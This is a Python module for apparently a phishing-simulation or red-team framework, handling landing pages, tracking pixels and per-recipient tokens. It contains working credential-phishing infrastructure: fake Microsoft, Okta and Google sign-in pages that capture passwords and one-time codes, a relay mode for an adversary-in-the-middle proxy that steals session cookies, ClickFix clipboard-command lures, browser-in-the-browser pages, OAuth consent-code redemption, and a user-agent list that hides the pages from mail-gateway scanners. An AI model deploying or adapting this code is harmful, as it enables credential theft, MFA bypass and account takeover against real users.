"""Landing pages: tracking links, credential capture, document-preview flow.

Two operational modes:

* ``store``  — credentials are written to the engagement DB (lab / awareness mode).
* ``relay``  — the page is cosmetic; the real authentication happens through the
               AiTM proxy, which captures the session cookie instead of the password.

Every hit is attributable to a recipient token, so click and capture rates are
per-person and per-variant rather than aggregate guesses.
"""
from __future__ import annotations

import base64
import datetime as dt
import html
import os
import secrets
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from jinja2 import Environment, FileSystemLoader, select_autoescape

from ..db import Store
from ..net.web import HttpServer, Request, Response, Router
from ..util import log, now

TEMPLATES = Path(__file__).with_name("templates")
PIXEL = base64.b64decode(
    "R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"
)


@dataclass
class LandingConfig:
    campaign: str
    engagement: str = ""               # when set, campaign lookup is engagement-scoped
    host: str = "0.0.0.0"
    port: int = 8080
    external_base: str = ""            # public URL used in links, e.g. https://login.example
    brand: str = "Contoso"
    product: str = "Workplace"
    theme: str = "login"               # login | doc
    mode: str = "store"                # store | relay
    redirect_after: str = ""           # real IdP / intranet URL; empty shows an error page
    education_url: str = ""            # awareness mode: send to training after capture
    accent: str = "#0f6cbd"
    certfile: str = ""
    keyfile: str = ""
    document: dict[str, Any] = field(default_factory=dict)
    trust_proxy: bool = False          # honour X-Forwarded-For (Caddy front)
    block_scanners: bool = False       # serve benign 404 to gateway URL scanners
    idp: str = "generic"               # generic | microsoft | okta | google (skin only)
    clickfix_command: str = ""         # theme=clickfix: clipboard payload ({token} substituted)
    clickfix_os: str = "windows"       # windows | macos instructions
    bitb_url: str = ""                 # theme=bitb: address-bar text (real IdP URL)
    idp_base: str = ""                 # endpoint base override for /oauth/callback redemption
    oauth_secret_env: str = "SEGF_OAUTH_CLIENT_SECRET"


IDP_PRESETS: dict[str, dict[str, str]] = {
    "microsoft": {"brand": "Microsoft", "product": "Sign in", "accent": "#0067b8"},
    "okta": {"brand": "Okta", "product": "Sign In", "accent": "#007dc1"},
    "google": {"brand": "Google", "product": "Sign in", "accent": "#1a73e8"},
}

# User-agents belonging to mail-gateway pre-click scanners and link checkers.
# They fetch every URL before the human does; answering them with the capture
# page both burns the token's "clicked" signal and teaches the gateway the
# payload. They get a boring 404 instead.
SCANNER_UA = (
    "proofpoint", "mimecast", "barracuda", "sophos", "urlscan", "virustotal",
    "googlebot", "bingbot", "duckduckbot", "yandexbot", "baiduspider",
    "headlesschrome", "phantomjs", "python-requests", "curl/", "wget/",
    "go-http-client", "okhttp", "masscan", "nuclei", "linkcheck", "botnet",
)


def is_scanner_ua(ua: str) -> bool:
    low = (ua or "").lower()
    return any(s in low for s in SCANNER_UA)


class Landing:
    def __init__(self, store: Store, cfg: LandingConfig) -> None:
        self.store = store
        self.cfg = cfg
        preset = IDP_PRESETS.get(cfg.idp or "generic")
        if preset:
            if cfg.brand == "Contoso":
                cfg.brand = preset["brand"]
            if cfg.accent == "#0f6cbd":
                cfg.accent = preset["accent"]
        if cfg.engagement:
            eng = store.engagement(cfg.engagement)
            if not eng:
                raise SystemExit(f"engagement '{cfg.engagement}' not found; create it first")
            self.campaign = store.campaign(cfg.campaign, int(eng["id"]))
        else:
            self.campaign = store.campaign(cfg.campaign)
        if not self.campaign:
            raise SystemExit(f"campaign '{cfg.campaign}' not found; create it first")
        self.env = Environment(
            loader=FileSystemLoader(str(TEMPLATES)),
            autoescape=select_autoescape(["html"]),
        )
        self.router = Router()
        self._wire()
        self.server = HttpServer(
            self.router, cfg.host, cfg.port, certfile=cfg.certfile or None,
            keyfile=cfg.keyfile or None, audit=self._audit,
            trust_proxy=cfg.trust_proxy,
        )

    def _scanner_blocked(self, req: Request) -> Response | None:
        if self.cfg.block_scanners and is_scanner_ua(req.ua):
            log().info("landing", "scanner UA turned away", ip=req.remote_ip,
                       ua=req.ua[:80], path=req.path)
            return Response.text("not found", 404)
        return None

    # ------------------------------------------------------------------ helpers
    def _token(self, req: Request, params: dict[str, str]) -> str:
        return (params.get("token") or req.query.get("t", [""])[0]
                or req.cookies.get("segf_t", ""))

    def _target(self, tok: str) -> dict[str, Any] | None:
        target = self.store.target_by_token(tok) if tok else None
        if target is not None and int(target["campaign_id"]) != int(self.campaign["id"]):
            return None  # token belongs to a different campaign instance
        return target

    def _render(self, name: str, **ctx: Any) -> Response:
        page = self.env.get_template(name).render(**ctx)
        return Response.html(page, headers={
            "Cache-Control": "no-store, no-cache, must-revalidate",
            "Pragma": "no-cache",
            "X-Frame-Options": "DENY",
        })

    def _record(self, tok: str, kind: str, req: Request, data: dict | None = None) -> None:
        target = self._target(tok)
        if not target or tok == "preview":
            return
        campaign_id = int(target["campaign_id"])
        if kind in ("open", "click", "credentials", "otp") and \
                self.store.capture_exists(campaign_id, tok, kind):
            return  # one capture per recipient per transition (scanner safe)
        self.store.add_capture(
            campaign_id=campaign_id, kind=kind, data=data or {}, token_=tok,
            person_id=target["person_id"], ip=req.remote_ip, ua=req.ua[:250],
        )
        self.store.event("INFO", "landing", f"{kind} captured",
                         {"token": tok, "ip": req.remote_ip},
                         engagement_id=int(target.get("engagement_id") or self.campaign["engagement_id"]))

    def _token_cookie(self, tok: str) -> str:
        secure = "; Secure" if self.cfg.external_base.startswith("https") else ""
        return f"segf_t={tok}; Path=/; HttpOnly; SameSite=Lax{secure}"

    def _link(self, tok: str) -> str:
        base = self.cfg.external_base.rstrip("/") or f"http://{self.cfg.host}:{self.cfg.port}"
        return f"{base}/t/{tok}"

    # ------------------------------------------------------------------ routes
    def _wire(self) -> None:
        r = self.router

        @r.route("GET", "/health")
        def health(req: Request, p: dict) -> Response:
            return Response.json({"ok": True, "campaign": self.cfg.campaign})

        @r.route("GET", "/")
        def root(req: Request, p: dict) -> Response:
            blocked = self._scanner_blocked(req)
            if blocked:
                return blocked
            return Response.redirect("/login")

        @r.route("GET", r"/px/(?P<token>[a-z0-9]+)\.gif")
        def pixel(req: Request, p: dict) -> Response:
            if self.cfg.block_scanners and is_scanner_ua(req.ua):
                return Response(200, PIXEL, {"Content-Type": "image/gif", "Cache-Control": "no-store"})
            self.store.mark_target(p["token"], "opened_at")
            self._record(p["token"], "open", req)
            return Response(200, PIXEL, {"Content-Type": "image/gif", "Cache-Control": "no-store"})

        @r.route("GET", r"/t/(?P<token>[a-z0-9]+)")
        def click(req: Request, p: dict) -> Response:
            blocked = self._scanner_blocked(req)
            if blocked:
                return blocked
            tok = p["token"]
            target = self._target(tok)
            if not target:
                return self._render("error.html", title="Link not found",
                                    message="This link is not valid or has expired.")
            self.store.mark_target(tok, "clicked_at")
            self._record(tok, "click", req)
            first = (target.get("name") or "").split(" ")[0] or target["email"].split("@")[0]
            if self.cfg.theme == "clickfix":
                command = (self.cfg.clickfix_command or "").replace("{token}", tok)
                resp = self._render("clickfix.html", brand=self.cfg.brand, accent=self.cfg.accent,
                                    clickfix_command=command, clickfix_os=self.cfg.clickfix_os)
            elif self.cfg.theme == "device":
                flow = self.store.pending_token_for_person(int(target["person_id"]))
                resp = self._render("device.html", brand=self.cfg.brand, accent=self.cfg.accent,
                                    user_code=flow["user_code"] if flow else "",
                                    verification_uri=(flow["verification_uri"] if flow else ""))
            elif self.cfg.theme == "bitb":
                resp = self._render("bitb.html", brand=self.cfg.brand, accent=self.cfg.accent,
                                    product=self.cfg.product, token=tok,
                                    user_email=target["email"],
                                    bitb_url=self.cfg.bitb_url or self.cfg.redirect_after or "https://login.microsoftonline.com",
                                    action=f"/login?t={tok}", error="")
            elif self.cfg.theme == "doc":
                resp = self._render("doc_preview.html",
                                    doc_name=self.cfg.document.get("name", "Shared document.pdf"),
                                    doc_title=self.cfg.document.get("title", "Document preview"),
                                    doc_intro=self.cfg.document.get("intro", "The document below has been shared with you."),
                                    doc_body=self.cfg.document.get("body", "Open the document to read the full content."),
                                    owner=self.cfg.document.get("owner", "Project Office"),
                                    modified=dt.date.today().strftime("%d %b %Y"),
                                    brand=self.cfg.brand, accent=self.cfg.accent,
                                    action=f"/login?t={tok}", first_name=first)
            else:
                resp = Response.redirect(f"/login?t={tok}")
            resp.headers["Set-Cookie"] = self._token_cookie(tok)
            return resp

        @r.route("GET", r"/login")
        def login_page(req: Request, p: dict) -> Response:
            blocked = self._scanner_blocked(req)
            if blocked:
                return blocked
            # Clicked state is marked only by the tracking-link route.
            tok = self._token(req, p)
            target = self._target(tok)
            return self._render(
                "login.html", brand=self.cfg.brand, product=self.cfg.product,
                heading="Sign in", token=tok, idp=self.cfg.idp,
                user_email=target["email"] if target else "",
                action=f"/login?t={tok}", accent=self.cfg.accent,
                error=req.query.get("e", [""])[0],
            )

        @r.route("POST", r"/login")
        def login_post(req: Request, p: dict) -> Response:
            form = req.form
            tok = form.get("t", "") or self._token(req, p)
            target = self._target(tok)
            if not target:
                return self._render("error.html", title="Session expired",
                                    message="Please reopen the link from your email.")
            creds = {"login": form.get("login", ""), "password": form.get("password", ""),
                     "path": req.path}
            if not creds["login"].strip() or not creds["password"]:
                return self._render(
                    "login.html", brand=self.cfg.brand, product=self.cfg.product,
                    heading="Sign in", token=tok, user_email=target["email"],
                    action=f"/login?t={tok}", accent=self.cfg.accent,
                    error="Enter your email and password to continue.")
            self.store.mark_target(tok, "cred_at")
            self._record(tok, "credentials", req, creds)
            log().info("landing", "credential pair captured", login=creds["login"], ip=req.remote_ip)
            if self.cfg.education_url:
                return Response.redirect(self.cfg.education_url)
            if self.cfg.mode == "relay":
                # Credentials are only useful against the live IdP through the proxy.
                return Response.redirect(self.cfg.redirect_after or "/o/expired")
            refresh = f"4;url={self.cfg.redirect_after}" if self.cfg.redirect_after else 0
            return self._render("success.html", heading="Signing you in",
                                message="Completing sign-in and returning you to your document.",
                                accent=self.cfg.accent, refresh=refresh)

        @r.route("GET", "/o/expired")
        def expired(req: Request, p: dict) -> Response:
            return self._render("error.html", title="This link has expired",
                                message="Return to your email and open the document again.")

        def _oauth_callback(req: Request, p: dict) -> Response:
            """Consent-grant landing: ?code&state lands here from the real IdP."""
            blocked = self._scanner_blocked(req)
            if blocked:
                return blocked
            params = {**{k: v[-1] for k, v in req.query.items()}, **req.form}
            code = params.get("code", "")
            state = params.get("state", "")
            err = params.get("error", "")
            row = self.store.token_by_state(state)
            if err or not row:
                log().warn("landing", "oauth callback without matching consent flow",
                           ip=req.remote_ip, error=err[:60])
                return self._render("error.html", title="Sign-in could not be completed",
                                    message="Please reopen the link from your email and try again.")
            if not code:
                return self._render("error.html", title="Sign-in could not be completed",
                                    message="The identity provider did not return an authorization code.")
            from ..identity.consent import redeem_consent_code

            secret = os.environ.get(self.cfg.oauth_secret_env or "", "")
            try:
                redeem_consent_code(self.store, row, code, client_secret=secret,
                                    endpoint_base=self.cfg.idp_base)
            except Exception as exc:
                log().warn("landing", f"oauth code redemption failed: {exc}", ip=req.remote_ip)
                return self._render("error.html", title="Sign-in could not be completed",
                                    message="Please reopen the link from your email and try again.")
            if self.cfg.education_url:
                return Response.redirect(self.cfg.education_url)
            if self.cfg.redirect_after:
                return Response.redirect(self.cfg.redirect_after)
            return self._render("success.html", heading="Signing you in",
                                message="Completing sign-in and returning you to your document.",
                                accent=self.cfg.accent, refresh=0)

        r.add("GET", "/oauth/callback", _oauth_callback)
        r.add("POST", "/oauth/callback", _oauth_callback)

        @r.route("GET", r"/o/(?P<token>[a-z0-9]+)")
        def outbound(req: Request, p: dict) -> Response:
            return Response.redirect(self.cfg.redirect_after or "/o/expired")

        @r.route("GET", r"/mfa")
        def mfa_page(req: Request, p: dict) -> Response:
            tok = self._token(req, p)
            target = self._target(tok)
            if not target:
                return self._render("error.html", title="Session expired")
            return self._render("mfa.html", brand=self.cfg.brand, token=tok,
                                action=f"/mfa?t={tok}", accent=self.cfg.accent,
                                error=req.query.get("e", [""])[0])

        @r.route("POST", r"/mfa")
        def mfa_post(req: Request, p: dict) -> Response:
            form = req.form
            tok = form.get("t", "") or self._token(req, p)
            target = self._target(tok)
            if not target:
                return self._render("error.html", title="Session expired")
            code = (form.get("code") or form.get("otp") or "").strip()
            if not code:
                return self._render("mfa.html", brand=self.cfg.brand, token=tok,
                                    action=f"/mfa?t={tok}", accent=self.cfg.accent,
                                    error="Enter the verification code to continue.")
            self.store.mark_target(tok, "otp_at")
            self._record(tok, "otp", req, {"code": code, "path": req.path})
            log().info("landing", "OTP captured", ip=req.remote_ip)
            if self.cfg.education_url:
                return Response.redirect(self.cfg.education_url)
            if self.cfg.redirect_after:
                return Response.redirect(self.cfg.redirect_after)
            return self._render("success.html", heading="Signing you in",
                                message="Completing sign-in and returning you to your document.",
                                accent=self.cfg.accent, refresh=0)

    # ------------------------------------------------------------------ audit
    def _audit(self, req: Request, resp: Response) -> None:
        log().info("landing", f"{req.method} {req.path} -> {resp.status}",
                   ip=req.remote_ip, ua=req.ua[:120])

    # ------------------------------------------------------------------ lifecycle
    def start(self):
        return self.server.start()

    def serve_forever(self) -> None:
        self.server.serve_forever()


def links_for_campaign(store: Store, campaign_name: str, base: str,
                       engagement_id: int | None = None) -> list[dict[str, str]]:
    camp = store.campaign(campaign_name, engagement_id)
    if not camp:
        raise SystemExit(f"campaign '{campaign_name}' not found")
    out = []
    for t in store.targets(camp["id"]):
        out.append({"email": t["email"], "name": t["name"], "token": t["token"],
                    "link": f"{base.rstrip('/')}/t/{t['token']}"})
    return out
